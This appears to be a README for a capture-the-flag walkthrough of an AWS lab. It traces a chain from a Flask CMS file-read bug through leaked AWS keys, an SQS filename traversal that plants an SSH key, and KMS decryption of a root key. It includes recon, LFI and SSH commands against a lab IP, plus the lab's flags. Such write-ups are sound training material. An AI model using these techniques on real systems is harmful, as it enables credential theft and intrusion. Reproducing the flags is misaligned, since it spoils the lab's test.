<div align="center">

<img src="assets/banner.gif" alt="Queued — animated banner" width="920">

# QUEUED

### AWS Cloud Lab · Nyan CMS → SQS → KMS → root

[![Target](https://img.shields.io/badge/target-54.160.61.233-ff7b72?style=flat-square)](https://img.shields.io)
[![Platform](https://img.shields.io/badge/platform-AWS%20EC2-ff9900?style=flat-square)](https://img.shields.io)
[![Difficulty](https://img.shields.io/badge/difficulty-medium-e3b341?style=flat-square)](https://img.shields.io)
[![Status](https://img.shields.io/badge/flags-2%2F2-7ee787?style=flat-square)](https://img.shields.io)
[![Author](https://img.shields.io/badge/walkthrough-Sharat%20S%20Unnithan-d2a8ff?style=flat-square)](https://img.shields.io)

**Full beginner guide:** [Guide.md](Guide.md) · **Plain-text report:** [Queued_Walkthrough.txt](Queued_Walkthrough.txt) · **Answers:** [answers.txt](answers.txt)

</div>

---

> **Training lab only.** Everything here was done against one authorized CTF host and the
> lab's own AWS account. All AWS keys, secrets and the decrypted SSH key are redacted.

---

## At a glance

| | |
|---|---|
| **Target** | `54.160.61.233` (`ec2-54-160-61-233.compute-1.amazonaws.com`) |
| **Hostname** | `ip-10-20-1-223` |
| **OS** | Ubuntu 24.04.5 LTS |
| **Open ports** | `22/tcp` OpenSSH 9.6p1 · `8080/tcp` Werkzeug 3.0.1 (Flask) |
| **Web app** | Nyan CMS (custom Flask CMS) |
| **Foothold** | `gregor` (uid 1001) via SSH key planted through SQS |
| **Root** | KMS-decrypted root SSH key from an S3 backup bucket |
| **User flag** | `6455efc98c9902567ebaccc61dc17124` |
| **Root flag** | `f33109e01d99d64775459d1dd41d593e` |

---

## Attack chain

```mermaid
flowchart LR
    A["LFI<br/>/editor?file="] --> B["AWS keys<br/>/proc/self/environ"]
    B --> C["IAM user web"]
    C --> D["SQS queue<br/>reports"]
    D --> E["cron /opt/report.sh<br/>runs as gregor"]
    E --> F["path traversal<br/>in filename"]
    F --> G["gregor SSH access"]
    G --> H["gregor AWS keys"]
    H --> I["S3 backups bucket"]
    I --> J["KMS decrypt"]
    J --> K["root SSH key"]
    K --> L["/root/root.txt"]
```

**One line:** a file-read bug leaks cloud keys → the cloud lets us write a file as
`gregor` → `gregor` can decrypt a root key from a backup bucket → root.

---

## Screenshots

> Rendered from the real captured terminal output. Click any image to open it full size.

<table>
<tr>
<td width="50%"><a href="assets/01_recon.png"><img src="assets/01_recon.png" alt="Recon"></a><br><sub><b>1.</b> ICMP filtered, full port scan → 22 / 8080</sub></td>
<td width="50%"><a href="assets/02_lfi.png"><img src="assets/02_lfi.png" alt="LFI"></a><br><sub><b>2.</b> Path traversal reads /etc/passwd and /proc/self/environ</sub></td>
</tr>
<tr>
<td width="50%"><a href="assets/03_sqs.png"><img src="assets/03_sqs.png" alt="SQS"></a><br><sub><b>3.</b> /opt/report.sh turns a queue message into a file write</sub></td>
<td width="50%"><a href="assets/04_user.png"><img src="assets/04_user.png" alt="User flag"></a><br><sub><b>4.</b> SSH as gregor → user flag</sub></td>
</tr>
<tr>
<td width="50%"><a href="assets/05_cloud.png"><img src="assets/05_cloud.png" alt="Cloud pivot"></a><br><sub><b>5.</b> gregor’s AWS keys → S3 backup → KMS decrypt</sub></td>
<td width="50%"><a href="assets/06_root.png"><img src="assets/06_root.png" alt="Root flag"></a><br><sub><b>6.</b> Root SSH → root flag</sub></td>
</tr>
<tr>
<td width="50%"><a href="assets/07_cleanup.png"><img src="assets/07_cleanup.png" alt="Cleanup"></a><br><sub><b>7.</b> Queue drained, injected key and probes removed</sub></td>
<td width="50%"><img src="assets/banner.png" alt="Banner"><br><sub>Animated banner (GIF) and SVG version in <code>assets/</code></sub></td>
</tr>
</table>

---

## Answer key

| Question | Answer | Source |
|---|---|---|
| What is the user flag? | `6455efc98c9902567ebaccc61dc17124` | `/home/gregor/user.txt` (uid 1001) |
| What is the root flag? | `f33109e01d99d64775459d1dd41d593e` | `/root/root.txt` (uid 0) |

---

## The five findings that matter

| # | Finding | Impact |
|---|---|---|
| 1 | **Path traversal / LFI** in `GET /editor?file=` | Read any `www-data`-readable file |
| 2 | **AWS keys in systemd `Environment=`** | IAM user `web` → SQS send |
| 3 | **Unsanitised filename in `/opt/report.sh`** (SQS consumer run by cron as `gregor`) | Arbitrary file write as `gregor` → `authorized_keys` |
| 4 | **Over-privileged IAM user `gregor`** (`s3:GetObject` + `kms:Decrypt`) | Read and decrypt the backup secret |
| 5 | **Root SSH key stored in an S3 backup** | Full root compromise |

---

## Reproduce the chain (short version)

```bash
# 1. Recon
nmap -Pn -sS -p- -T4 --min-rate 4000 --max-retries 1 --open 54.160.61.233

# 2. LFI: read the environment (AWS keys)
curl -sS "http://54.160.61.233:8080/editor?file=/proc/self/environ"

# 3. Send an SQS message that writes gregor's authorized_keys
#    (boto3, using the leaked "web" credentials)
#    filename=../.ssh/authorized_keys,content=<your public key>

# 4. SSH as gregor and read the user flag
ssh -i gregor_key gregor@54.160.61.233 'cat ~/user.txt'

# 5. Use gregor's ~/.aws credentials, read the backup bucket, kms:Decrypt
#    → root@queued private key

# 6. SSH as root and read the root flag
ssh -i root_key root@54.160.61.233 'cat /root/root.txt'
```

The long, beginner-friendly version with every flag explained is in **[Guide.md](Guide.md)**.

---

## Repository layout

```text
.
├── README.md                     <- this page
├── Guide.md                      <- complete beginner guide
├── Queued_Walkthrough.txt        <- plain-text operator report
├── answers.txt                   <- clean question -> answer list
├── build_assets.py               <- regenerates the screenshots and banner
├── assets/
│   ├── banner.gif / banner.svg   <- animated banner
│   ├── 01_recon.png ... 07_cleanup.png
│   └── *.html                    <- source used for the screenshots
├── evidence/                     <- raw logs, nmap output, auth attempts
└── loot/                         <- downloaded artefacts and lab keys (mode 600)
```

---

## Credits

**Walkthrough, enumeration, exploitation and guide: Sharat S Unnithan.**

Lab / room design: **LainKusanagi**.

Tools: `nmap`, `curl`, Python 3, `boto3`, OpenSSH, Chromium, ImageMagick, Pillow.

> If you reuse this material, keep the redactions and credit the original room author.

---

<div align="center">

<img src="assets/banner.svg" alt="Queued animated SVG banner" width="760">

**user** `6455efc98c9902567ebaccc61dc17124` · **root** `f33109e01d99d64775459d1dd41d593e`

*Happy hacking — ethically.*

</div>
